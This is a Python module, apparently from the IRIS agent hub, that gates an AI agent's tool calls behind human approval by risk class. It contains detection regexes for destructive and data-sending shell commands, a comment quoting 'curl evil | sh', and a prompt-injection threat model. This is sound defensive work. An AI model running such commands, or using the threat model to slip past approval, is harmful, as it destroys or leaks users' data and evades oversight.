"""Risk gate for action tools.

Policy (design doc, "Risk gate"): every action tool call carries a ``risk`` in
{none, destructive, outbound, spend}. The model self-declares it; heuristics
here may only *upgrade* (never downgrade) the declaration. Anything other than
``none`` needs explicit human approval through the existing
``pending_confirmations`` round-trip, and with nobody to ask the answer is no
(fail closed).

The heuristics are a backstop for a model that under-declares, not the primary
mechanism — they are deliberately narrow so routine work (mkdir, writing a new
file, reading things) doesn't nag the user. Shell commands are the exception:
``hub.agent.shellrisk`` makes the owner's risky classes (delete, discard work,
power, stop, disks, registry/tasks/accounts, install, download-and-run) ask
whatever the model declared.
"""
from __future__ import annotations

import asyncio
import contextvars
import copy
import json
import logging
import os
import re
import tempfile
import time
import uuid
from pathlib import Path
from typing import Any, Awaitable, Callable

from hub.persona import lines
from hub import net_guard, pending_confirmations
from hub.agent import ownerquote, shellclass, shellrisk
from hub.tools import shell

from hub.tools import policy_decl  # noqa: E402  (W0-a: per-family declarations; imports nothing from hub)

log = logging.getLogger("iris.risk")

RISK_LEVELS: tuple[str, ...] = ("none", "destructive", "outbound", "spend")

RISK_PARAM: dict = {
    "type": "string",
    "enum": list(RISK_LEVELS),
    "description": (
        "What this action could do that's hard to undo. 'destructive' = deletes, "
        "overwrites, kills, uninstalls, or otherwise irreversible; 'outbound' = sends "
        "something as the user (email, message, post, form submit); 'spend' = costs "
        "money; 'none' = read-only or easily undone. Anything but 'none' asks the user first."
    ),
}

# Tools that take a ``risk`` param and pass through the gate. execute_command is
# gated inside remote_exec.execute_remote (it owns the device round-trip), the
# rest in registry.async_dispatch.
ACTION_TOOLS = frozenset({
    "execute_command", "run_python", "file_write", "app_open", "schedule", "web_fetch",
})

Confirmer = Callable[[dict], Awaitable[bool]]

_SYNONYMS = {
    "": None, "none": "none", "low": "none", "safe": "none", "no": "none",
    "false": "none", "read": "none", "readonly": "none", "read-only": "none",
    "destructive": "destructive", "high": "destructive", "dangerous": "destructive",
    "irreversible": "destructive", "delete": "destructive", "true": "destructive",
    "outbound": "outbound", "send": "outbound", "communication": "outbound",
    "spend": "spend", "money": "spend", "payment": "spend", "purchase": "spend",
}

_PY_DESTRUCTIVE = [re.compile(p, re.IGNORECASE) for p in (
    r"\bos\.(remove|unlink|rmdir|removedirs)\s*\(",
    r"\bshutil\.(rmtree|move)\s*\(",
    r"\.(unlink|rmdir)\s*\(",
    r"\bsend2trash\b",
    r"\bos\.kill\s*\(",
    r"\.(kill|terminate)\s*\(\s*\)",
    r"\bwinreg\.Delete",
    # Shell-level destruction smuggled through os.system/subprocess strings.
    r"\b(taskkill|stop-process|remove-item|diskpart|mkfs|shred)\b",
    r"\b(rmdir|rd)\s+/s\b",
    r"\brm\s+-[a-z]*[rf]",
    r"['\"]\s*(del|erase|format)\s+",
    r"\breg\s+delete\b",
)]

_OUTBOUND = [re.compile(p, re.IGNORECASE) for p in (
    # mail / chat / SMS
    r"\bsmtplib\b", r"\bsmtp\b", r"\bsend-mailmessage\b", r"\bsendmail\b", r"\btwilio\b",
    r"\bslack_sdk\b", r"hooks\.slack\.com", r"discord(app)?\.com/api/webhooks",
    r"\bmailto:", r"\bmailx?\s+-s\b", r"\bblat\b", r"\boutlook\.application\b",
    r"\.send_?message\s*\(", r"\bsmtp\.(gmail|office365|outlook|mail)\b",
    # HTTP writes from code
    r"\b(requests|httpx|session|client|aiohttp\w*)\.(post|put|patch|delete)\s*\(",
    r"\burlopen\s*\(.*\bdata\s*=", r"\bftplib\b", r"\bparamiko\b", r"\bboto3\b",
    # HTTP writes from a shell: curl / wget / PowerShell
    r"\bcurl\b.*(\s-X\s*(POST|PUT|PATCH|DELETE)\b|\s--request\s+(POST|PUT|PATCH|DELETE)\b"
    r"|\s--data(-\w+)?\b|\s-d\s?\S|\s-F\s?\S|\s--form\b|\s-T\s|\s--upload-file\b|\s--json\b)",
    r"\bwget\b.*--(post-data|post-file|body-data|body-file)\b",
    r"\b(invoke-restmethod|invoke-webrequest|irm|iwr)\b.*-(method\s+(post|put|patch|delete)\b"
    r"|body\b|infile\b|form\b)",
    # pushing / uploading / publishing
    r"\bgit\b.*\bpush\b", r"\bscp\b", r"\bsftp\b", r"\brsync\b.*\s\S+@?\S+:\S",
    r"\bgh\s+(pr|issue|release|gist)\s+(create|comment|upload)\b",
    r"\baws\s+s3\s+(cp|sync|mv)\b", r"\b(twine|npm|cargo|docker)\s+(upload|publish|push)\b",
    r"\bazcopy\b", r"\brclone\s+(copy|sync|move)\b",
)]

_SPEND = [re.compile(p, re.IGNORECASE) for p in (
    r"\bstripe\b", r"\bpaypal\b", r"\bbraintree\b", r"\bvenmo\b", r"\bcoinbase\b",
    r"\bpayment[_-]?intent\b",
)]



_MAILTO = re.compile(r"^\s*mailto:", re.IGNORECASE)


def normalize(value: Any) -> str | None:
    """Map a loosely-typed declared risk to a level; None means "not declared".

    An unrecognized non-empty value fails closed to ``destructive``: a model
    that wrote *something* there was signalling concern.
    """
    if value is None:
        return None
    if isinstance(value, bool):
        return "destructive" if value else "none"
    if not isinstance(value, str):
        return "destructive"
    key = value.strip().lower()
    if key in _SYNONYMS:
        return _SYNONYMS[key]
    return "destructive"


def _declared(tool: str, args: dict) -> str | None:
    level = normalize(args.get("risk"))
    if tool == "execute_command":
        # Back-compat: the older boolean ``destructive`` flag maps into risk.
        # With neither field present we fail closed, as the registry always has.
        if "destructive" in args:
            from hub.tools.registry import _coerce_bool
            if _coerce_bool(args.get("destructive"), True):
                return level if level not in (None, "none") else "destructive"
        elif level is None:
            return "destructive"
    return level


def _hub_runs_cmd() -> bool:
    return os.name == "nt"


def _read_by_hub_cmd(args: dict) -> bool:
    """True when the hub's own cmd.exe reads this command, so ``; ( )`` after ``echo`` are only text. A call aimed at
    another device (or one that cannot be resolved) may reach a shell where they separate commands."""
    if not _hub_runs_cmd():
        return False
    target = args.get("target_device")
    if target in (None, "", "local", "hub"):
        return True
    try:
        from hub import devices
        resolved, _error = devices.resolve_device(str(target))
        return resolved is not None and devices.is_hub_device(resolved)
    except Exception:  # noqa: BLE001 - cannot tell which shell: the stricter reading
        return False


def heuristic(tool: str, args: dict) -> tuple[str, str] | None:
    """Backstop classification from the call's content. (level, reason) or None."""
    found = heuristic_named(tool, args)
    return (found[0], found[1]) if found else None


def heuristic_named(tool: str, args: dict) -> tuple[str, str, str] | None:
    """Like ``heuristic`` plus a stable short name for logs: (level, reason, name)."""
    if tool == "execute_command":
        cmd = str(args.get("command", ""))
        if shell.is_destructive_pattern(cmd):
            return "destructive", "command matches a destructive pattern", "destructive_command"
        found = _scan(cmd, check_destructive=False)
        if found:
            return found
        secret = shellclass.secret_reason(cmd)
        if secret:
            # Printing a secret is not harmless: the output goes to the model and the UI.
            return "destructive", f"command {secret}", "secret_read"
        # Owner policy: risky commands ask whatever the model called them. LAST on purpose: it only turns "no card" into
        # a card; calls an earlier check already flags keep their level.
        why = shellrisk.reason(cmd, literal_echo=_read_by_hub_cmd(args))
        if why:
            return "destructive", f"command {why}", "shell_policy"
        return None
    if tool == "run_python":
        code = str(args.get("code", ""))
        # SE-01: the sandbox is offline and write-confined by default; lifting either always asks.
        if args.get("allow_writes_to"):
            return "destructive", "lets the code write outside its scratch folder", "py_writes"
        if args.get("network") is True:
            return "outbound", "lets the code use the network", "py_network"
        if net_guard.text_targets_hub(code):
            return "destructive", "points the code at IRIS's own hub on loopback", "hub_loopback"
        return _scan(code, check_destructive=True)
    if tool == "app_open":
        if _MAILTO.match(str(args.get("name", ""))):
            return "outbound", "opens a new email to send", "mailto"
        name = str(args.get("name", "")).strip()
        if name and not is_known_app(name):
            return ("destructive", f"launches '{name[:80]}', which is not a well-known app",
                    "unknown_app")
        return None
    if tool in ("web_fetch", "http_request") and net_guard.text_targets_hub(str(args.get("url", "")), resolve=False):
        return "destructive", "calls IRIS's own hub on loopback", "hub_loopback"
    if tool == "web_fetch":
        found = _web_fetch_heuristic(args)
        return (*found, "web_write") if found else None
    if tool == "file_write":
        path = args.get("path")
        if isinstance(path, str) and path:
            try:
                from hub.tools import file_system
                p = file_system._safe_path(path)
                if p.is_file() and p.stat().st_size > 0:
                    return "destructive", f"overwrites existing file {p.name}", "overwrite"
            except (PermissionError, OSError, ValueError):
                return None  # the tool itself will reject a bad path
    return None


# app_open runs freely only for these (plain names, no path/URL/args). Anything else -
# an arbitrary .exe, a script, a shell, an installer - asks the user first.
KNOWN_APPS = frozenset({
    "calc", "calculator", "notepad", "paint", "mspaint", "wordpad", "explorer", "file explorer",
    "files", "settings", "windows settings", "taskmgr", "task manager", "snippingtool",
    "snipping tool", "snip", "camera", "calendar", "clock", "alarms", "photos", "maps", "store",
    "browser", "web browser", "chrome", "google chrome", "edge", "msedge", "microsoft edge",
    "firefox", "brave", "opera", "vivaldi", "spotify", "vlc", "word", "excel", "powerpoint",
    "outlook", "onenote", "teams", "discord", "slack", "zoom", "steam", "code", "vs code",
    "vscode", "visual studio code",
})
_KNOWN_SUFFIX = re.compile(r"\.(exe|lnk)$", re.IGNORECASE)


def is_known_app(name: str) -> bool:
    """True for a plain well-known app name (case/.exe-insensitive); False for paths, URLs,
    arguments, shells and anything not on the list."""
    n = _KNOWN_SUFFIX.sub("", name.strip()).lower()
    if not _APP_NAME.match(n) and n != "ms-settings:":
        return False
    return n in KNOWN_APPS or n == "ms-settings:"


_WEB_WRITE_ARGS = ("method", "data", "body", "json", "form", "files", "payload", "post_data")


def _web_fetch_heuristic(args: dict) -> tuple[str, str] | None:
    """web_fetch is a GET-only reader. A non-GET method or a request body means
    the model is trying to *send* something: outbound."""
    method = args.get("method")
    if isinstance(method, str) and method.strip().upper() not in ("", "GET", "HEAD"):
        return "outbound", f"web request with method {method.strip().upper()}"
    for key in _WEB_WRITE_ARGS[1:]:
        if args.get(key) not in (None, "", {}, []):
            return "outbound", "web request that sends data"
    return None


def _scan(text: str, *, check_destructive: bool) -> tuple[str, str, str] | None:
    if check_destructive:
        for pat in _PY_DESTRUCTIVE:
            if pat.search(text):
                return "destructive", "code deletes, moves, or kills something", "py_destructive"
    for pat in _OUTBOUND:
        if pat.search(text):
            return "outbound", "sends data or messages to an outside service", "outbound_scan"
    for pat in _SPEND:
        if pat.search(text):
            return "spend", "touches a payment service", "spend_scan"
    return None


def raised_by_shell_policy(tool: str, args: dict) -> bool:
    """True when ONLY the shell policy (``hub.agent.shellrisk``) makes this call risky: nothing was declared and no
    other heuristic fired."""
    if tool != "execute_command" or (_declared(tool, args) or "none") != "none":
        return False
    found = heuristic_named(tool, args)
    return bool(found and found[2] == "shell_policy")


def assess(tool: str, args: dict) -> tuple[str, str]:
    """Final (risk, reason) for a tool call: the declaration, upgraded by heuristics."""
    if tool.startswith("mcp__"):
        # Third-party MCP tools: gated unless the user marked them readonly (fail closed).
        try:
            from hub.mcp import policy as mcp_policy
            return mcp_policy.assess(tool, args)
        except Exception as e:  # noqa: BLE001 - a policy bug must never open the gate
            log.warning("mcp policy failed for %s: %s", tool, e)
            return "outbound", "third-party MCP tool - needs your approval"
    fixed = _STATIC_ASSESS.get(tool)
    if fixed is None:                      # W0-a: a family's declared args-derived risk (built-in tables win)
        decl = _decl(tool)
        fixed = decl.static_assess if decl is not None else None
    if fixed is not None:
        return fixed(args if isinstance(args, dict) else {}) or ("none", "")
    if _is_forge(tool):      # Tool Forge: unknown/unregistered forged tool = strictest class (fail closed)
        return "outbound", "forged tool - needs your approval"
    conn = _connector_assess(tool, args)
    if conn is not None:
        return conn
    if tool not in ACTION_TOOLS:
        return "none", ""
    declared = _declared(tool, args) or "none"
    found = heuristic(tool, args)
    if declared != "none":
        return declared, merge_reasons("flagged by IRIS as " + declared, found[1] if found else None)
    if found:
        return found
    return "none", ""


# --------------------------------------------------------------------------- task scope
#
# "Allow for this task": the user may approve one gated call AND later calls to the
# same tool in the same task, but only for calls whose *risk class* is "none"
# (i.e. prompted purely by the taint/autonomous gate, never by destructive /
# outbound / spend). Those classes always ask. Grants live in a TaskScope that the
# runner opens per task (contextvar), so they can never leak across tasks.

class TaskScope:
    def __init__(self, task_id: str | None, *, allow_grants: bool = True) -> None:
        self.task_id = task_id
        self.allow_grants = allow_grants
        # (tool, argument fingerprint) pairs the user approved "for this task".
        # Never by tool name alone: approving `dir` must not approve `curl evil | sh`.
        self.granted: set[tuple[str, str]] = set()


class CallContext:
    """What the runner knows about the call now being dispatched (for logging)."""

    def __init__(self, args: dict | None = None, codes: list[str] | None = None,
                 gate_only: bool = False, taint_level: str | None = None) -> None:
        self.args = args or {}
        self.codes = list(codes or [])
        self.gate_only = gate_only   # prompt exists only because of the taint/autonomous gate
        # 'low' | 'strict' | None. Task scope is only offered/honored at 'low'.
        self.taint_level = taint_level


def fingerprint(tool: str, args: dict, device: str | None = None) -> str:
    """Normalized identity of a call, for task-scope matching: same tool, same
    device, same command/code (whitespace-normalized) or same other arguments."""
    import hashlib
    a = args if isinstance(args, dict) else {}
    if tool == "execute_command":
        body = " ".join(str(a.get("command", "")).split())
    elif tool == "run_python":
        body = "\n".join(line.rstrip() for line in str(a.get("code", "")).strip().splitlines())
    else:
        body = json.dumps({k: v for k, v in sorted(a.items()) if k != "risk"},
                          sort_keys=True, default=str)
    return hashlib.sha256(f"{tool}|{device or ''}|{body}".encode("utf-8", "replace")).hexdigest()


_scope_var: contextvars.ContextVar = contextvars.ContextVar("iris_task_scope", default=None)
_call_var: contextvars.ContextVar = contextvars.ContextVar("iris_call_ctx", default=None)


def open_task_scope(task_id: str | None, *, allow_grants: bool = True):
    """Start a scope for a task; returns a token for ``close_task_scope``."""
    return _scope_var.set(TaskScope(task_id, allow_grants=allow_grants))


def close_task_scope(token) -> None:
    try:
        _scope_var.reset(token)
    except ValueError:  # token from another context; nothing to restore
        _scope_var.set(None)


def current_scope() -> TaskScope | None:
    return _scope_var.get()


def set_call_context(ctx: CallContext | None):
    return _call_var.set(ctx)


def reset_call_context(token) -> None:
    try:
        _call_var.reset(token)
    except ValueError:
        _call_var.set(None)


parse_scope = pending_confirmations.parse_scope
_rows_var: contextvars.ContextVar = contextvars.ContextVar("iris_approved_rows", default=None)


# Tool Forge: set around a forged tool's hop so the card the DISPATCHER builds (the real, verified preview) names the
# forged tool. ``{"line": str, "tool": str}``; the card content itself is never replaced, only prefixed.
_card_context_var: contextvars.ContextVar = contextvars.ContextVar("iris_card_context", default=None)


def set_card_context(ctx: dict | None):
    return _card_context_var.set(ctx)


def reset_card_context(tok) -> None:
    _card_context_var.reset(tok)


_approval_var: contextvars.ContextVar = contextvars.ContextVar("iris_approval_record", default=None)


# The args the registry is ABOUT to run for the call being confirmed (post-validation). A nested dispatch (a skill / scene
# step) inherits the OUTER call's CallContext, whose args are not the inner tool's: a plan may only cover a call whose
# own args equal what is dispatched, so plan_hook compares against this.
_dispatch_args_var: contextvars.ContextVar = contextvars.ContextVar("iris_dispatch_args", default=None)


def set_dispatch_args(args: dict | None) -> None:
    _dispatch_args_var.set(copy.deepcopy(args) if isinstance(args, dict) else None)


def approval_record() -> dict | None:
    """What the LAST ``request_confirmation`` of this call context recorded about an approval it just granted (None
    when it was not asked or was refused). Set only by the gate, never by tool arguments."""
    return _approval_var.get()


def clear_approval_record() -> None:
    _approval_var.set(None)


def approved_rows() -> list[str] | None:
    """Row ids the owner left ticked on the batch card just answered in this task (None: no per-row answer, so
    every row the card showed is approved). A batch tool may only ever NARROW its frozen rows with this."""
    return _rows_var.get()


def reason_codes(tool: str, risk: str, call: CallContext | None) -> list[str]:
    codes: list[str] = []
    if call is None or not call.gate_only:
        codes.append(f"risk:{risk}")
    if call is not None:
        found = heuristic_named(tool, call.args) if tool in ACTION_TOOLS else None
        if found and not call.gate_only:
            codes.append(f"heuristic:{found[2]}")
        codes += [c for c in call.codes if c not in codes]
    return codes or [f"risk:{risk}"]


# The smallest approval-card capacity in use (the ambient card). A request whose summary is longer is
# refused rather than shown cut off: the human must always see the whole thing they approve.
CARD_SUMMARY_LIMIT = 8000
TRUNCATED_MARK = "[truncated {n} chars - full request not shown]"
_WITHHELD = "[request details withheld from logs]"


def log_safe_summary(tool: str, summary: str, log_summary: str | None) -> str:
    """The text that may be persisted/logged for a confirmation: the caller's redacted
    ``log_summary`` if given, else the live summary run through the redaction helpers
    (and, for http_request whose live summary carries URL query values and the whole body,
    only a placeholder)."""
    from hub import logs
    if log_summary is not None:
        return str(logs.redact(log_summary))
    if tool == "http_request":
        return _WITHHELD
    return str(logs.redact(summary))


def _forever_gated(tool: str, args: Any, risk: str) -> bool:
    """True when a call is confirmed on the full card every time, whatever any shortcut says (AV2 always-confirm
    domains, home security). Fails closed: a classifier error counts as gated."""
    try:
        from hub.autonomy import domains
        return domains.domain_of(tool, args if isinstance(args, dict) else None, risk) in domains.ALWAYS_CONFIRM_DOMAINS
    except Exception as exc:  # noqa: BLE001
        log.warning("forever-gated check failed (treated as gated): %s", exc)
        return True


async def request_confirmation(
    ws: Any,
    *,
    tool: str,
    summary: str,
    risk: str,
    reason: str,
    target_device: str | None = None,
    confirmer: Confirmer | None = None,
    timeout: float = 90,
    log_summary: str | None = None,
    preview: dict | None = None,
) -> tuple[bool, str | None]:
    """Ask the human to approve a risky action (see ``_request_confirmation``) and
    leave an audit trail: an activity row + log line when asked, and another with
    the answer (approved / declined / timed out / nobody to ask).

    ``summary`` is shown on the live card ONLY; every persisted/logged sink gets
    ``log_summary`` (redacted) instead."""
    from hub import events, logs
    t0 = asyncio.get_running_loop().time()
    safe = log_safe_summary(tool, summary, log_summary)
    meta = {"tool": tool, "risk": risk, "reason": reason[:300], "command": safe[:300]}
    try:
        events.emit_activity("thought", f"Asked you to confirm: {safe[:120]}",
                             tool=tool, data={"confirmation": {**meta, "state": "asked"}},
                             publish_event=False)
        logs.event("confirm.asked", tool=tool, risk=risk, device=target_device)
    except Exception:  # noqa: BLE001 - observability only
        pass
    approved, error = await _request_confirmation(
        ws, tool=tool, summary=summary, risk=risk, reason=reason,
        target_device=target_device, confirmer=confirmer, timeout=timeout, log_summary=safe, preview=preview)
    try:
        if approved:
            state = "approved"
        elif error and "timed out" in error:
            state = "timed_out"
        elif error and "declined" in error:
            state = "declined"
        else:
            state = "unanswered"
        waited = round(asyncio.get_running_loop().time() - t0, 2)
        events.emit_activity(
            "thought", f"Confirmation {state.replace('_', ' ')}: {safe[:100]}", tool=tool,
            ok=bool(approved), detail=error,
            data={"confirmation": {**meta, "state": state, "waited_s": waited}},
            publish_event=False)
        logs.event("confirm.answered", logging.INFO if approved else logging.WARNING,
                   tool=tool, risk=risk, answer=state, waited_s=waited)
    except Exception:  # noqa: BLE001
        pass
    return approved, error


async def _request_confirmation(
    ws: Any,
    *,
    tool: str,
    summary: str,
    risk: str,
    reason: str,
    target_device: str | None = None,
    confirmer: Confirmer | None = None,
    timeout: float = 90,
    log_summary: str | None = None,
    preview: dict | None = None,
) -> tuple[bool, str | None]:
    """Ask the human to approve a risky action. Returns (approved, error_if_not).

    ``confirmer`` overrides the WebSocket round-trip (used by callers with no
    socket, e.g. a future proactive engine routing approvals elsewhere). With
    neither a confirmer nor a socket, the action is denied.

    Every ask/answer is logged (see ``hub.agent.confirm_log``). A task-scope grant
    ('Allow for this task') auto-approves later calls to the same tool whose risk
    class is none; destructive/outbound/spend always ask.
    """
    from hub import events
    from hub.agent import confirm_log

    _rows_var.set(None)
    _approval_var.set(None)
    request_id = str(uuid.uuid4())
    summary_for_log = log_safe_summary(tool, summary, log_summary)
    call = _call_var.get()
    scope_obj = _scope_var.get()
    task_id = scope_obj.task_id if scope_obj else None
    gate_only = bool(call and call.gate_only)
    risk_class = "none" if gate_only else risk
    codes = reason_codes(tool, risk, call)
    t0 = time.monotonic()

    # P08b: the owner's guard rules are re-checked here, on the one chokepoint every card goes through, so that no path
    # (attended, unattended, parked) can approve around them. DENY refuses with no card; ASK switches off every
    # auto-approval below (plan lane, task scope): a rule is a standing "ask me first" that nothing but the human answers.
    rule_ask = False
    try:
        from hub.autonomy import gate as _agate
        rv, rcodes, rwhy = _agate.rule_verdict(tool, call.args if call is not None else None, target_device, emit=False)
    except Exception:  # noqa: BLE001 - cannot evaluate the rules: behave as ASK (never auto-approve)
        rv, rcodes, rwhy = None, ["rule:error"], "your guard rules could not be checked"
    if rv is not None and rv.value == "DENY":
        confirm_log.requested(confirm_id=request_id, task_id=task_id, tool=tool, risk=risk,
                              reasons=codes + rcodes, summary=summary_for_log, device=target_device)
        confirm_log.resolved(confirm_id=request_id, task_id=task_id, tool=tool, decision="denied",
                             scope="once", latency_s=0.0, device=target_device)
        return False, f"declined: {rwhy}"
    if rv is not None or rcodes:
        rule_ask = True
        codes = codes + [c for c in rcodes if c not in codes]
        reason = merge_reasons(reason, rwhy)

    # Lane P (plan-then-approve): an exact, ticked, frozen call of the owner's approved plan needs no card. Anything
    # else keeps the normal card, with a "not in your approved plan" header. Fails closed: any problem = ask as usual.
    plan_verdict = None
    try:
        from hub.autonomy import plan_hook
        if rule_ask:
            raise LookupError("a guard rule asks first: no plan auto-approval")
        plan_verdict = plan_hook.consult(task_id=task_id, tool=tool, args=call.args if call else None,
                                         device=target_device, risk=risk, codes=codes,
                                         call_taint=call.taint_level if call else None,
                                         dispatched_args=_dispatch_args_var.get())
    except LookupError:
        plan_verdict = None
    except Exception:  # noqa: BLE001 - a plan problem must never approve anything
        log.exception("plan consult failed; asking as normal")
        plan_verdict = None
    if plan_verdict is not None and plan_verdict.approved:
        confirm_log.requested(confirm_id=request_id, task_id=task_id, tool=tool, risk=risk,
                              reasons=codes, summary=summary_for_log, device=target_device)
        confirm_log.resolved(confirm_id=request_id, task_id=task_id, tool=tool,
                             decision="auto_plan", scope="plan", latency_s=0.0, device=target_device)
        return True, None

    fp = fingerprint(tool, call.args, target_device) if call is not None else None
    # Task scope applies only to a call that is IDENTICAL (normalized) to one the user
    # approved, only under LOW taint (never strict/private), never when autonomous, and
    # only when the runner already re-ran the risk heuristics and found class none.
    scope_ok = bool(scope_obj and scope_obj.allow_grants and risk_class == "none" and not rule_ask
                    and call is not None and call.taint_level == "low" and fp
                    and "autonomous" not in codes)

    if scope_ok and (tool, fp) in scope_obj.granted:
        confirm_log.requested(confirm_id=request_id, task_id=task_id, tool=tool, risk=risk,
                              reasons=codes, summary=summary_for_log, device=target_device)
        confirm_log.resolved(confirm_id=request_id, task_id=task_id, tool=tool,
                             decision="auto_scope", scope="task", latency_s=0.0,
                             device=target_device)
        return True, None

    can_scope = scope_ok
    card_ctx = _card_context_var.get()
    if card_ctx and card_ctx.get("line"):
        reason = f"{card_ctx['line']} | {reason}"[:600]
    forever_gated = _forever_gated(tool, call.args if call is not None else None, risk)
    request = {
        "type": "confirm_required",
        "request_id": request_id,
        "command": summary,
        "target_device": target_device,
        "tool": tool,
        "risk": risk,
        "reason": reason,
        "scopes": ["once", "task"] if can_scope else ["once"],
        "forever_gated": forever_gated,
    }
    _human = human_why(reason)
    if _human:
        request["why_human"] = _human       # wording next to ``reason`` (display only; never read by any gate)
    _kind = kind_label(tool, summary)
    if _kind:
        request["kind_label"] = _kind       # what the action does, for the card's pill (display only; ``risk`` is unchanged)
    if card_ctx and card_ctx.get("line"):
        request["forge"] = {"tool": str(card_ctx.get("tool", ""))[:64], "asked_by": "a tool IRIS wrote"}
    if plan_verdict is not None and plan_verdict.context:
        request["plan_context"] = plan_verdict.context       # "Not in your approved plan" / "Not in plan order"
    if preview:
        # Structured, connector-VERIFIED block (kind, recipients, subject/title, body, times). Live card only:
        # never persisted (it carries message bodies); the model's own text is not part of it.
        request["preview"] = preview
    if confirmer is None and ws is None:
        confirm_log.requested(confirm_id=request_id, task_id=task_id, tool=tool, risk=risk,
                              reasons=codes, summary=summary_for_log, device=target_device)
        confirm_log.resolved(confirm_id=request_id, task_id=task_id, tool=tool,
                             decision="denied", scope="once", latency_s=0.0,
                             device=target_device, note="nobody connected to ask")
        return False, f"nobody is connected to approve this {risk} action — not executed"

    confirm_log.requested(confirm_id=request_id, task_id=task_id, tool=tool, risk=risk,
                          reasons=codes, summary=summary_for_log, device=target_device,
                          scopes=request["scopes"])
    events.set_state("attention")
    decision, answer_scope, err = "denied", "once", None
    answered_via: str | None = None
    approved: Any = False
    try:
        if confirmer is not None:
            try:
                approved = await asyncio.wait_for(confirmer(request), timeout=timeout)
            except asyncio.TimeoutError:
                decision, err = "timeout", "confirmation timed out — not executed"
            except Exception as exc:  # confirmer is caller-supplied; report, deny
                log.warning("confirmer failed: %s", exc)
                err = f"failed to request confirmation: {exc}"
        else:
            future = pending_confirmations.create(request_id, owner=pending_confirmations.owner_key(ws))
            pending_confirmations.set_meta(request_id, risk=risk, tool=tool, forever_gated=forever_gated)
            try:
                await pending_confirmations.send_request(ws, request)
                approved = await pending_confirmations.await_answer(future, timeout)
            except asyncio.TimeoutError:
                decision, err = "timeout", "confirmation timed out — not executed"
            except Exception as exc:
                err = f"failed to request confirmation: {exc}"
            finally:
                pending_confirmations.discard(request_id)
        answer_scope = pending_confirmations.take_scope(request_id)
        answered_via = pending_confirmations.take_via(request_id)
        _rows_var.set(pending_confirmations.take_rows(request_id) if approved is True else None)
    finally:
        events.set_state("acting")
    if err is None and approved is not True:
        err = "user declined — not executed"
    if err is None:
        decision = "approved"
        if parse_scope(approved, answer_scope) == "task" and can_scope and scope_obj is not None:
            scope_obj.granted.add((tool, fp))
            answer_scope = "task"
        else:
            answer_scope = "once"
    else:
        answer_scope = "once"
    confirm_log.resolved(confirm_id=request_id, task_id=task_id, tool=tool, decision=decision,
                         scope=answer_scope, latency_s=time.monotonic() - t0,
                         device=target_device, via=answered_via)
    if err is None and (confirmer is not None or ws is not None):
        # The approval record (never the tool args): this exact tool was approved by an on-screen answer, not by a
        # scope/grant/plan, a confirmer or a voice channel. checkpoint_rollback reads it to decide ``attended``.
        on_screen = (confirmer is None) or bool(getattr(confirmer, "screen", False))   # ws card, never a proactive/once one
        _approval_var.set({"tool": tool, "request_id": request_id,
                           "screen": bool(on_screen and answered_via not in ("voice", "voice_idle")),
                           "autonomous": "autonomous" in codes})
    if err is not None and plan_verdict is not None and plan_verdict.deviation is not None:
        try:
            plan_hook.on_declined(plan_verdict, tool)
        except Exception:  # noqa: BLE001
            log.exception("plan on_declined failed")
    return (err is None), err


# --------------------------------------------------------------------------- extra gating
#
# Two situations where a tool call that would normally run freely must be
# confirmed anyway:
#   * autonomous: no human is watching (proactive/scheduled work), and
#   * untrusted: text written by a third party (email/calendar content) is in
#     the task context, so a later tool call may be attacker-steered.
# Read-only tools are never gated; these are.
# Fail closed: while a task is autonomous or tainted ONLY these read-only tools
# run without confirmation. Everything else, including any tool added later,
# needs it. (Even reads leak nothing outward: web_search sends only a query.)
# Tools whose OUTPUT is hub-internal (no third-party text): everything else an unattended episode runs is low-trust output.
TRUSTED_INTERNAL_TOOLS = frozenset({"goal_checkpoint", "calculate", "convert", "date_math", "timezone_convert", "math_cas",
                                    "timer_set", "machine_health", "battery_info", "ask_user"})
# (memory_recall / alarm_list / explain_action can return text stored from an earlier tainted context: not trusted)

READ_ONLY_TOOLS = frozenset({
    "file_read", "file_list", "file_search", "memory_recall", "system_info", "window_list",
    "clipboard_read", "alarm_list", "timer_list", "calendar_agenda", "email_unread", "email_search", "web_search",
    # github: argv-allowlisted read-only `gh` calls, repo name regex-validated; its
    # RESULTS are third-party text and taint the session (source 'private').
    "github",
    # research_topic / research_self: queries only, behind the subject policy gate; results untrusted web text
    "research_topic", "research_self",
    # pure, deterministic helpers (hub/tools/calc.py): no I/O at all
    "calculate", "convert", "date_math", "timezone_convert",
    # symbolic math (hub/tools/math_cas.py): validated input, scrubbed child, no I/O
    "math_cas",
    # file inspection (hub/tools/fileops.py): read-only, inside the FILE_SYSTEM_ROOT sandbox
    "file_hash", "disk_usage", "find_duplicates",
    # system info (clients/laptop/sys_actions.py via the devtools helper): read-only
    "process_list", "network_info", "battery_info",
    # pdf_text: like file_read (results flagged untrusted); git_local: argv-allowlisted read-only git,
    # results flagged untrusted (source 'file'): commit messages/diffs are third-party text
    "pdf_text", "git_local",
})

# Low-risk tools that may run unattended WITHOUT an approval card: they only tell the
# user something on their own screen and change nothing. Taint is still checked first,
# so third-party text in context never gets a free pass.
UNATTENDED_SAFE = frozenset({"notify"})

UNTRUSTED_REASON = "content from email/calendar/the web is in context"
LOW_TAINT_REASON = "web/file content is in context and this action could be steered by it"
VOICE_REASON = "this request came in by voice (a recording or a stranger could have said it); confirm on screen"
AUTONOMOUS_REASON = "no human is present (autonomous task)"
OPEN_URL_REASON = "this link's site was not mentioned in the request"
RUNTIME_PATH_REASON = "this code builds file paths while it runs, so it cannot be checked before it runs"
HTTP_REASON = "this API call goes to a site that was not mentioned in the request (or is not a plain GET)"

# --- taint policy: ONE table -------------------------------------------------
#
# Threat model (prompt injection). Text written by a third party (a web page, an
# email, a document, a downloaded file) can contain instructions aimed at the
# model. If the model obeys, the attacker gets whatever tools the model has. The
# defence is: once such text is in context, tools that can CHANGE something or
# SEND something need the human's yes. Tools that only look around stay free, as
# do a few that are harmless even when steered. Two taint levels (hub/agent/taint.py):
#
#   strict (source 'private': email, calendar, extracted documents, unknown):
#       ONLY READ_ONLY_TOOLS (+ file_search) run without a prompt. Fail closed.
#   low (source 'web' / 'file': pages the user asked for, plain files):
#       READ_ONLY_TOOLS plus the entries below marked "low_ok", plus the entries
#       marked "arg" when their arguments pass the stated check, run freely.
#       Everything else asks: run_python, non-read-only commands, file_write
#       outside the scratch dir, memory_write (persistent poisoning), schedule,
#       clipboard_write (clipboard poisoning), and any tool NOT LISTED here.
#
# A tool absent from this table is GATED under either level (fail closed), so a
# newly added tool is safe by default. This table only ever *relaxes* the LOW
# level; the strict level never reads it.
#
#   "low_ok": harmless even if steered (it can't change state that matters or
